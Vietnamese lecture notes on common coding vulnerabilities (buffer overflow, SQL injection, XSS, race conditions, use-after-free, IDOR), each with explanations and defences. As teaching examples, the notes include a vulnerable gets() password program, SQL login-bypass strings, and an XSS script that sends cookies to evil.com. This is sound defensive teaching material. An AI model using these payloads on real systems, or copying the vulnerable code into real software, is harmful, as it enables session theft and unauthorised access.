---

tags:

- secure-software-engineering
- common-vulnerabilities
- buffer-overflow
- sql-injection
- xss
- race-condition
- memory-safety
---

# Common Coding Vulnerabilities

## Tổng quan

Bài giảng tuần 2 đi sâu vào các lỗ hổng lập trình phổ biến nhất — những thứ xuất hiện hàng ngày trong thực tế và là nguyên nhân gốc rễ của hầu hết các sự cố bảo mật. Hiểu các lỗ hổng này từ góc độ kỹ thuật là bước đầu tiên và thiết yếu để có thể phòng chống chúng. Slide phân loại vulnerability thành hai nhóm lớn: (I) Background — nền tảng về thuật ngữ và thống kê, và (II) Common Vulnerabilities — phân tích kỹ thuật từng loại. Các nguồn tham chiếu chính: **CVE** (cve.mitre.org), **Exploit Database** (exploit-db.com), và **NVD** (nvd.nist.gov).

## Phần I: Background — Nền tảng và Thuật ngữ

### Các nguồn thông tin về Vulnerability

- **CVE (Common Vulnerabilities and Exposures)**: Database chuẩn hóa các vulnerability đã được biết đến, mỗi entry có một mã định danh duy nhất (ví dụ: CVE-2014-0160 = Heartbleed). Quản lý bởi MITRE.
- **NVD (National Vulnerability Database)**: Database của NIST, tích hợp và mở rộng thông tin CVE, bổ sung severity score (CVSS).
- **Exploit Database**: Kho lưu trữ các exploit công khai, dùng cho nghiên cứu và penetration testing.

> [!note] Thống kê CVE theo thời gian Số lượng CVE được báo cáo tăng đều mỗi năm, phản ánh cả sự gia tăng thực sự của vulnerability lẫn sự cải thiện trong công tác phát hiện và báo cáo. Tất cả các loại vulnerability đều liên tục xuất hiện qua từng năm — đây không phải vấn đề đã được giải quyết.

### Danh sách các Common Vulnerabilities trong bài giảng

- Buffer Overflow
- Unvalidated Input (SQL Injection)
- Cross-Site Scripting (XSS)
- Race Conditions
- Dangling Pointer Vulnerability
- Broken Authentication and Session Management
- Insecure Direct Object References (IDOR)
- Access Control Problems
- Integer Overflow / Underflow
- Memory Safety issues

## Phần II: Phân tích kỹ thuật từng Vulnerability

### 1. Buffer Overflow

#### Định nghĩa và cơ chế

**Buffer** là một vùng bộ nhớ chính của chương trình được phân bổ để lưu một biến cụ thể, với **ranh giới cố định**. Ví dụ: `char buff[10]` phân bổ đúng 10 byte.

**Buffer overflow** xảy ra khi dữ liệu được ghi **vượt quá ranh giới trái hoặc phải** của buffer. Ví dụ: `char buff[10]; buff[10] = 'a';` — chỉ số hợp lệ là `0..9`, nhưng `buff[10]` đã vượt ra ngoài.

> [!warning] Quan trọng về ngôn ngữ Buffer overflow **có thể xảy ra trong C/C++** nhưng **không dễ xảy ra trong Java/C#** vì các ngôn ngữ này có runtime bounds checking tự động. Đây là một trong những lý do chính khiến Java/C# được coi là an toàn hơn về memory safety.

#### Cấu trúc bộ nhớ của một process (Linux 32-bit)

Hiểu layout bộ nhớ là nền tảng để hiểu tại sao buffer overflow nguy hiểm:

```
Địa chỉ cao (0xc0000000)
┌────────────────────────────┐
│        Kernel space        │ ← User code CANNOT access (Segfault nếu thử)
├────────────────────────────┤
│    Stack (grows DOWN ↓)    │ ← Local variables, return addresses, stack frames
│         ...                │
├────────────────────────────┤
│  Memory Mapping Segment    │ ← File mappings, dynamic libraries (e.g., libc.so)
│         ...                │
├────────────────────────────┤
│    Heap (grows UP ↑)       │ ← Dynamic allocation (malloc/new)
├────────────────────────────┤
│       BSS Segment          │ ← Uninitialized static variables (filled với 0)
├────────────────────────────┤
│      Data Segment          │ ← Static variables đã được khởi tạo
├────────────────────────────┤
│  Text Segment (ELF)        │ ← Binary image của process (/bin/gonzo)
└────────────────────────────┘
Địa chỉ thấp (0x08048000)
```

> [!note] Stack frame Mỗi lần gọi function, một **stack frame** mới được push lên stack chứa: local variables, **return address** (địa chỉ quay về sau khi function kết thúc), và previous frame pointer (FP). Đây là điểm quan trọng nhất để hiểu tấn công buffer overflow.

#### Hậu quả khi overflow xảy ra

Khi overflow xảy ra, điều thường xảy ra là... **không có gì** — và đó chính là điều nguy hiểm. Chương trình tiếp tục chạy nhưng đã **ghi đè lên vùng nhớ của biến khác** (heap overflow) hoặc thậm chí **ghi đè lên return address trên stack** (stack overflow).

```c
// Example 1: Heap overflow
char *ptr = (char*) malloc(10);
ptr[10] = 'c'; // Ghi vào vùng nhớ NGOÀI buffer nhưng thường không crash ngay!

// Example 2: Stack-based overflow thông qua unsafe function
char buff[10] = {0};
strcpy(buff, "This String Will Overflow the Buffer"); // 36 chars > 10!
```

#### Buffer Overflow Attack — Tấn công thực tế

```c
#include <stdio.h>
#include <string.h>

int main(void) {
    char buff[15];
    int pass = 0;
    printf("\n Enter the password : \n");
    gets(buff);  // ← NGUY HIỂM: gets() không kiểm tra độ dài!
    if (strcmp(buff, "thegeekstuff")) {
        printf("\n Wrong Password \n");
    } else {
        printf("\n Correct Password \n");
        pass = 1;
    }
    if (pass) {
        printf("\n Root privileges given to the user \n");
    }
    return 0;
}
```

Kết quả thực tế:

```
$ ./example
Enter the password: hhhhhhhhhhhhhhhhhhhh   ← Sai password, nhưng...
Wrong Password
Root privileges given to the user           ← Vẫn được cấp quyền root!
```

**Tại sao?** Vì chuỗi dài đã **ghi đè lên biến `pass`** (nằm ngay sau `buff` trên stack). Giá trị `pass` bị thay đổi thành non-zero → điều kiện `if (pass)` đúng.

#### Code Injection Attack — Khai thác nâng cao

Tấn công tinh vi hơn không chỉ ghi đè biến mà **inject và thực thi malicious code**:

1. **Inject malicious code**: Nhúng shellcode vào bộ nhớ của target process thông qua user input
2. **Overwrite return address**: Dùng buffer overflow để ghi đè **return address trên stack** bằng địa chỉ của malicious code
3. **Execute**: Khi function return, CPU nhảy đến địa chỉ mới → malicious code chạy

> [!example] NOP Sled technique **Vấn đề**: Rất khó tính chính xác địa chỉ bắt đầu của malicious code trong bộ nhớ vì stack layout thay đổi mỗi lần chạy.
> 
> **Giải pháp**: Dùng **NOP sled** (trượt NOP) — chèn một chuỗi dài các lệnh NOP (No Operation, mã 0x90) trước malicious code. Khi return address trỏ đến BẤT KỲ đâu trong vùng NOP, CPU sẽ "trượt" qua tất cả NOP và đến malicious code. Tỷ lệ thành công tăng đáng kể.

#### Biện pháp phòng chống Buffer Overflow

1. **Dùng ngôn ngữ type-safe**: Java, C#, Python — có automatic bounds checking
2. **Bounds checking**: Luôn kiểm tra độ dài trước khi ghi vào buffer (`strncpy` thay vì `strcpy`, `fgets` thay vì `gets`)
3. **Canary value**: Đặt một giá trị đặc biệt (canary) giữa local variables và return address. Trước khi function return, kiểm tra xem canary còn nguyên vẹn không — nếu bị thay đổi → có overflow
4. **Address Space Layout Randomization (ASLR)**: Ngẫu nhiên hóa địa chỉ bộ nhớ mỗi lần chạy, khiến attacker khó tính địa chỉ cụ thể
5. **Non-executable stack (NX/DEP)**: Đánh dấu vùng stack là non-executable

### 2. Memory Safety — Phân loại đầy đủ

**Memory safety** là trạng thái được bảo vệ khỏi các bug và security vulnerability khi thao tác với bộ nhớ.

#### Access Errors (Lỗi truy cập)

|Lỗi|Mô tả|
|---|---|
|**Buffer overflow**|Out-of-bound writes — ghi vượt ranh giới buffer|
|**Buffer over-read**|Out-of-bound reads — đọc vượt ranh giới (ví dụ: Heartbleed)|
|**Race condition**|Concurrent reads/writes to shared memory không được đồng bộ|
|**Invalid page fault**|Truy cập pointer ngoài virtual memory space|
|**Use after free**|Dereference dangling pointer — trỏ đến vùng nhớ đã được giải phóng|

#### Memory Leaks (Rò rỉ bộ nhớ)

|Lỗi|Mô tả|
|---|---|
|**Stack exhaustion**|Stack bị tràn, thường do đệ quy vô tận|
|**Heap exhaustion**|Heap bị dùng hết do không `free()` sau khi dùng|
|**Double free**|Gọi `free()` hai lần với cùng địa chỉ → corruption heap|
|**Invalid free**|Truyền địa chỉ không hợp lệ cho `free()` → corrupt heap|
|**Mismatched free**|Dùng `delete` cho bộ nhớ cấp phát bằng `malloc`, hoặc `free` cho bộ nhớ cấp phát bằng `new`|
|**Unwanted aliasing**|Nhiều pointer trỏ đến cùng vùng nhớ, dẫn đến unexpected modification|

### 3. Integer Overflow và Underflow

#### Định nghĩa

**Integer overflow** xảy ra khi kết quả của một phép tính **vượt quá giá trị lớn nhất** có thể biểu diễn bởi kiểu dữ liệu integer. Ví dụ với `int` 32-bit có signed: giá trị max là `2,147,483,647 (INT_MAX)`. Nếu cộng thêm 1 → kết quả là `-2,147,483,648 (INT_MIN)`.

```c
// Ví dụ "Another Kind of Overflow" trong slide
// Nếu size là một giá trị lớn và bị overflow thành giá trị nhỏ/âm
// thì malloc sẽ cấp phát buffer rất nhỏ → buffer overflow tiếp theo!
size_t size = large_value;
char *buf = malloc(size + 1); // Nếu size = SIZE_MAX, thì size+1 = 0!
```

> [!warning] Tại sao Integer Overflow nguy hiểm? Severity: **HIGH**. Nếu giá trị overflow được dùng làm **số byte để cấp phát buffer**, buffer sẽ được cấp phát với kích thước cực nhỏ → tạo ra **buffer overflow ngay tiếp theo**. Đây là một lỗ hổng kinh điển trong các hàm xử lý size/length.

#### Các operator có thể gây Integer Overflow

Các operator CÓ THỂ gây overflow: `+`, `-`, `*`, `/`, `%`, `++`, `--`, `+=`, `-=`, `*=`, `/=`, `%=`, `<<=`, `<<=`, unary `-`.

Các operator KHÔNG gây overflow: `>>`, `&`, `|`, `^`, `~`, `!`, `&&`, `||`, `<`, `>`, `<=`, `>=`, `==`, `!=`, `?:`, `=`, `>>=`, `^=`, `&=`, `|=`, unary `+`.

### 4. Dangling Pointer (Con trỏ treo)

#### Định nghĩa

**Dangling pointer** (con trỏ treo) là pointer đang trỏ đến vùng nhớ đã bị **giải phóng (freed)** hoặc **không còn hợp lệ**. Còn gọi là **use-after-free** vulnerability.

```c
// Ví dụ điển hình dangling pointer
int *p = malloc(sizeof(int));
*p = 42;
free(p);        // Vùng nhớ được giải phóng
*p = 100;       // UNDEFINED BEHAVIOR! p là dangling pointer
// Vùng nhớ này có thể đã được cấp phát lại cho mục đích khác
// → ghi đè dữ liệu khác, hoặc bị attacker kiểm soát
```

#### Tại sao Dangling Pointer nguy hiểm?

Sau khi `free()`, vùng nhớ đó có thể được **cấp phát lại** cho mục đích khác (heap reuse). Nếu attacker có thể kiểm soát nội dung được ghi vào vùng nhớ được cấp phát lại, rồi chương trình tiếp tục dùng dangling pointer để đọc/ghi → **attacker kiểm soát được luồng thực thi**.

CVE thực tế liên quan đến use-after-free rất phổ biến trong các trình duyệt (Chrome, Firefox), kernel Linux...

### 5. Unvalidated Input: SQL Injection

#### Cơ chế tấn công

**SQL injection** xảy ra khi input của người dùng được **concatenate trực tiếp** vào SQL query mà không được sanitize, cho phép attacker **thay đổi cấu trúc query gốc** thành một query khác có mục đích khác.

**Query bình thường:**

```sql
SELECT * FROM db_user 
WHERE username='<USERNAME>' AND password='<PASSWORD>';
```

**Tấn công cơ bản** — Attacker biết username hợp lệ (ví dụ `Zac`) và nhập password:

```
password: ' OR '0'='0
```

Query trở thành:

```sql
SELECT * FROM db_user 
WHERE (username='Zac') AND (password='' OR '0'='0');
-- '0'='0' luôn TRUE → password check bị bypass!
```

**Tấn công nâng cao** — Không cần biết username, nhập cả hai:

```
username: ' OR '0'='0
password: ' OR '0'='0
```

Query trở thành:

```sql
SELECT * FROM db_user 
WHERE username='' OR '0'='0' AND password='' OR '0'='0';
-- Trả về TẤT CẢ user trong database!
```

> [!example] Case Study: TalkTalk (2015) Từ 15-21/10/2015, hacker dùng SQL injection để đánh cắp dữ liệu của **156,959 khách hàng** (tên, địa chỉ, ngày sinh, số điện thoại, email) và thông tin ngân hàng của **15,656 khách hàng**. TalkTalk bị phạt £400,000 — mức phạt kỷ lục tại Anh thời điểm đó.

#### Biện pháp phòng chống SQL Injection

1. **Prepared Statements / Parameterized Queries** (**BEST PRACTICE**): Tách cấu trúc SQL ra khỏi dữ liệu. Database compile SQL trước, sau đó bind user input như data thuần túy — input không bao giờ được interpret là code.
2. **ORM (Object-Relational Mapping)**: Hibernate, Entity Framework... tự động dùng prepared statements
3. **Input Validation**: Kiểm tra format input ở "entry gate" trước khi đến database
4. **Least Privilege**: Database account chỉ có quyền tối thiểu cần thiết (ví dụ: chỉ SELECT, không có DROP/DELETE)
5. **Stored Procedures** (với parameterization): Nếu stored procedure dùng parameterized query thì an toàn, nhưng nếu dùng dynamic SQL bên trong vẫn có thể vulnerable

### 6. Cross-Site Scripting (XSS)

#### Cơ chế tấn công

**XSS (Cross-Site Scripting)** xảy ra khi một trang web phản chiếu input của người dùng lại trong HTML mà không escape, cho phép attacker **inject malicious script** để thực thi trong browser của victim.

**Kịch bản:**

- Website lấy comment mới nhất từ database và hiển thị thẳng vào HTML:

```python
# Website code (dễ bị XSS):
print "<html>"
print "Latest comment:"
print database.latestComment  # Không escape!
print "</html>"
```

- Attacker submit comment chứa script:

```html
<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>
```

- HTML kết quả:

```html
<html>
Latest comment:
<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>
</html>
```

- Victim load trang → browser thực thi script → **cookie bị đánh cắp** → attacker hijack session của victim

#### Các loại XSS

- **Stored XSS (Persistent)**: Script được lưu vào database và phục vụ cho tất cả người dùng xem trang đó (ví dụ trên)
- **Reflected XSS**: Script được nhúng vào URL và chỉ ảnh hưởng người dùng click vào URL độc đó
- **DOM-based XSS**: Xảy ra thuần túy ở phía client, không qua server

#### Biện pháp phòng chống XSS

1. **HTML Entity Encoding** (BEST PRACTICE): Convert ký tự đặc biệt thành HTML entities: `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`... Browser sẽ hiển thị text literal thay vì thực thi code.
2. **Input Validation và Sanitization**: Loại bỏ/từ chối các ký tự nguy hiểm
3. **Content Security Policy (CSP)**: HTTP header hạn chế nguồn script được phép load

> [!warning] Thứ tự quan trọng: Sanitize TRƯỚC KHI Validate Theo CERT rule IDS11-J: **phải hoàn thành sanitization và normalization TRƯỚC KHI** thực hiện validation. Ví dụ: nếu blacklist `<script>` nhưng normalize sau (loại bỏ Unicode), attacker có thể dùng `<scr​Ωipt>` để bypass blacklist — sau khi loại bỏ `Ω` sẽ thành `<script>` nhưng validation đã pass rồi.

### 7. Race Condition

#### Định nghĩa

**Race condition** là tình huống không mong muốn xảy ra khi hai hay nhiều thread/process cùng cố gắng truy cập và sửa đổi **shared resource** đồng thời, và kết quả cuối cùng phụ thuộc vào **thứ tự thực thi không xác định** (timing) của chúng.

#### Ví dụ minh họa: count++

Hai thread cùng thực hiện `count++` (giả sử `count` ban đầu = 0):

Mỗi `count++` thực ra là **3 bước** ở mức machine code:

1. **LOAD**: Đọc giá trị của `count` từ memory vào register
2. **ADD**: Cộng 1 vào register
3. **STORE**: Ghi giá trị mới từ register về memory

**Kịch bản lý tưởng** (expected):

```
Thread1: LOAD(0) → ADD(1) → STORE(1)
Thread2:                              LOAD(1) → ADD(1) → STORE(2)
Kết quả: count = 2 ✓
```

**Kịch bản race condition** (có thể xảy ra):

```
Thread1: LOAD(0) → ADD(1) → (bị preempted)
Thread2:           LOAD(0) → ADD(1) → STORE(1)
Thread1:                               STORE(1)  ← Ghi đè kết quả của Thread2!
Kết quả: count = 1 ✗ (mất 1 increment!)
```

> [!note] Tại sao count++ không atomic? Dù trông có vẻ là một lệnh, `count++` trong C/Java **không phải atomic operation**. CPU phải đọc-tính-ghi trong 3 bước riêng biệt. Bất kỳ thread nào cũng có thể bị preempt (tạm dừng) giữa các bước đó.

#### Ứng dụng thực tế: Withdraw từ tài khoản ngân hàng

Nếu hai thread cùng gọi `withdraw(100)` đồng thời trên tài khoản có $100:

- Thread 1 đọc balance = 100, kiểm tra 100 >= 100 → OK
- Thread 2 đọc balance = 100, kiểm tra 100 >= 100 → OK (chưa bị update!)
- Thread 1 trừ: balance = 0
- Thread 2 trừ: balance = -100 ← **Rút tiền âm!**

#### Biện pháp phòng chống Race Condition

1. **Synchronization (Đồng bộ hóa)**: Dùng `synchronized` (Java), `mutex`/`lock` (C++) để đảm bảo chỉ một thread truy cập shared resource tại một thời điểm
2. **Atomic Operations**: Dùng `AtomicInteger`, `AtomicLong` (Java) hoặc `std::atomic` (C++) — các phép toán atomic không thể bị interrupt giữa chừng
3. **Immutability**: Thiết kế shared data là immutable (bất biến) — không thể sửa đổi → không có race condition
4. **Thread-local storage**: Mỗi thread có bản copy riêng của data → không share → không có race
5. **Testing**: Dùng race detector tools (ThreadSanitizer), stress testing với nhiều thread

### 8. Broken Authentication và Session Management

#### Vấn đề

Authentication và session management là hai điểm tấn công thường bị implement sai:

**Ví dụ 1: Session/Token Leakage**

- Web app lưu session token trong URL (`?session=abc123`) hoặc expose cho JavaScript
- User click link đến third-party site → token bị lộ qua `Referer` header
- Hoặc user chia sẻ screenshot → token bị lộ trong URL
- → Attacker dùng token đó để **hijack session**

**Ví dụ 2: Missing Session Expiration**

- App cấp authentication token tồn tại lâu dài, không yêu cầu re-authentication cho sensitive action
- User mất điện thoại hoặc laptop
- → Attacker mở browser và **có full access không cần đăng nhập lại**

#### Biện pháp phòng chống

- Lưu session token trong **HTTP-only cookies** (không accessible bởi JavaScript)
- Dùng **HTTPS** để tránh token bị sniff trên network
- Thiết lập **session expiration** phù hợp
- **Invalidate token** ngay khi logout
- Yêu cầu **re-authentication** cho sensitive operations (đổi password, chuyển tiền...)

### 9. Insecure Direct Object References (IDOR)

#### Định nghĩa

**IDOR** xảy ra khi một ứng dụng dùng **user-supplied input trực tiếp để truy cập object** (file, database record, key...) mà không kiểm tra quyền truy cập của người dùng đó.

#### Ví dụ điển hình

URL của ứng dụng ngân hàng: `https://bank.com/account?id=12345`

Nếu attacker thay đổi `id=12345` thành `id=12346`, và server không kiểm tra xem người dùng có quyền xem account 12346 không → attacker xem được tài khoản của người khác.

Tương tự với file download: `https://app.com/download?file=report_john.pdf` → thử `report_admin.pdf`

#### Biện pháp phòng chống

- Luôn kiểm tra **authorization** (người dùng có quyền truy cập object này không?) — không chỉ authentication (người dùng đã đăng nhập chưa?)
- Dùng **indirect reference maps**: ánh xạ internal ID → external ID ngẫu nhiên cho mỗi user session
- **Principle of Least Privilege**: User chỉ có quyền trên data của chính họ

### 10. Access Control Problems

#### Tổng quan

Access control (kiểm soát quyền truy cập) là cơ chế đảm bảo user chỉ thực hiện được những gì họ được phép. Lỗi access control có thể dẫn đến:

- **Privilege escalation**: User thường trở thành admin
- **Unauthorized data access**: Đọc/sửa/xóa dữ liệu của người khác
- **Bypass of security controls**: Bỏ qua các kiểm tra bảo mật

> [!warning] Authentication ≠ Authorization **Authentication** = xác thực danh tính ("Bạn là ai?") **Authorization** = kiểm tra quyền hạn ("Bạn được làm gì?")
> 
> Rất nhiều vulnerability xảy ra khi developer chỉ kiểm tra authentication (đã đăng nhập chưa?) mà quên kiểm tra authorization (có quyền làm việc này không?).

## So sánh tổng quan các Vulnerability

|Vulnerability|Layer|Attacker cần gì|Hậu quả điển hình|
|---|---|---|---|
|Buffer Overflow|Memory / C code|Input không được kiểm tra|Remote code execution, privilege escalation|
|SQL Injection|Database|Form input, URL parameter|Data breach, authentication bypass|
|XSS|Browser / HTML|Form input, URL|Session hijacking, malware distribution|
|Race Condition|Concurrency|Concurrent access|Data corruption, financial fraud|
|Dangling Pointer|Memory / C code|Heap manipulation|Remote code execution|
|IDOR|Application logic|URL/parameter manipulation|Unauthorized data access|
|Auth/Session|Web session|Token theft, weak config|Account takeover|
|Integer Overflow|Memory / arithmetic|Carefully crafted large input|Buffer overflow chain|

## Bài tập trong slide

### Exercise 1: Buffer Overflow Demo

**Đề:** Hiểu tại sao chương trình password ở trên cấp quyền root dù password sai.

> [!tip] Gợi ý Vẽ layout của stack frame cho hàm `main()`. Đặt `buff[15]` và `int pass` trên stack. Khi input quá dài, các byte overflow từ `buff` sẽ ghi đè lên `pass`. Vì `pass` được kiểm tra là non-zero (không phải bằng 1), bất kỳ giá trị nào được ghi vào đều làm `if(pass)` là true.

### Exercise 2: SQL Injection

**Đề:** Thảo luận các cách phòng chống SQL Injection.

> [!tip] Gợi ý Prepared Statements là best practice. Khi viết `SELECT * FROM users WHERE id = ?`, database compile query trước, sau đó bind `?` với giá trị user input — giá trị đó KHÔNG BAO GIỜ được interpret là SQL code, chỉ là data.

### Exercise 3: Race Condition

**Đề:** Thảo luận cách phòng chống hoặc phát hiện race condition.

> [!tip] Gợi ý Để phòng chống: sử dụng synchronized blocks/methods trong Java, mutex/lock trong C++. Để phát hiện: dùng ThreadSanitizer (TSan), hoặc stress testing với nhiều thread đồng thời. Hãy nghĩ về trade-off giữa thread safety và performance.

## Tóm tắt & Takeaways

- **Buffer overflow** vẫn là vulnerability nguy hiểm nhất và lâu đời nhất — xảy ra khi C/C++ code không kiểm tra bounds. Có thể dẫn đến remote code execution thông qua stack smashing và code injection.
- **Memory layout** cần được hiểu rõ: stack chứa return address — đây là mục tiêu chính của buffer overflow attack.
- **SQL injection** bypass authentication bằng cách biến đổi cấu trúc query. **Prepared statements** là biện pháp phòng chống chuẩn.
- **XSS** inject script vào browser của victim. **HTML encoding** là biện pháp phòng chống chuẩn. Thứ tự **sanitize → validate** là bắt buộc.
- **Race condition** xảy ra khi shared state không được đồng bộ đúng cách. `count++` KHÔNG phải atomic operation.
- **Dangling pointer** (use-after-free) cực kỳ nguy hiểm — dễ biến thành remote code execution khi attacker kiểm soát được heap reuse.
- ==Đặc điểm chung của hầu hết vulnerability: đều liên quan đến **thiếu validation input** hoặc **thiếu kiểm tra ranh giới** (bounds, permissions, types).==
- **Defense-in-depth**: Không có một biện pháp nào hoàn hảo — cần nhiều lớp phòng thủ kết hợp.

## Liên kết kiến thức

- [[Defensive Coding C-C++]]
- [[Defensive Coding Java]]
- [[Memory Safety trong C-C++]]
- [[SQL Injection Prevention]]
- [[XSS Prevention]]
- [[Race Conditions và Concurrency]]
- [[OWASP Top 10]]
- [[CVE và NVD Database]]
- [[Secure Software Engineering Process]]
- [[Security Testing Foundations]]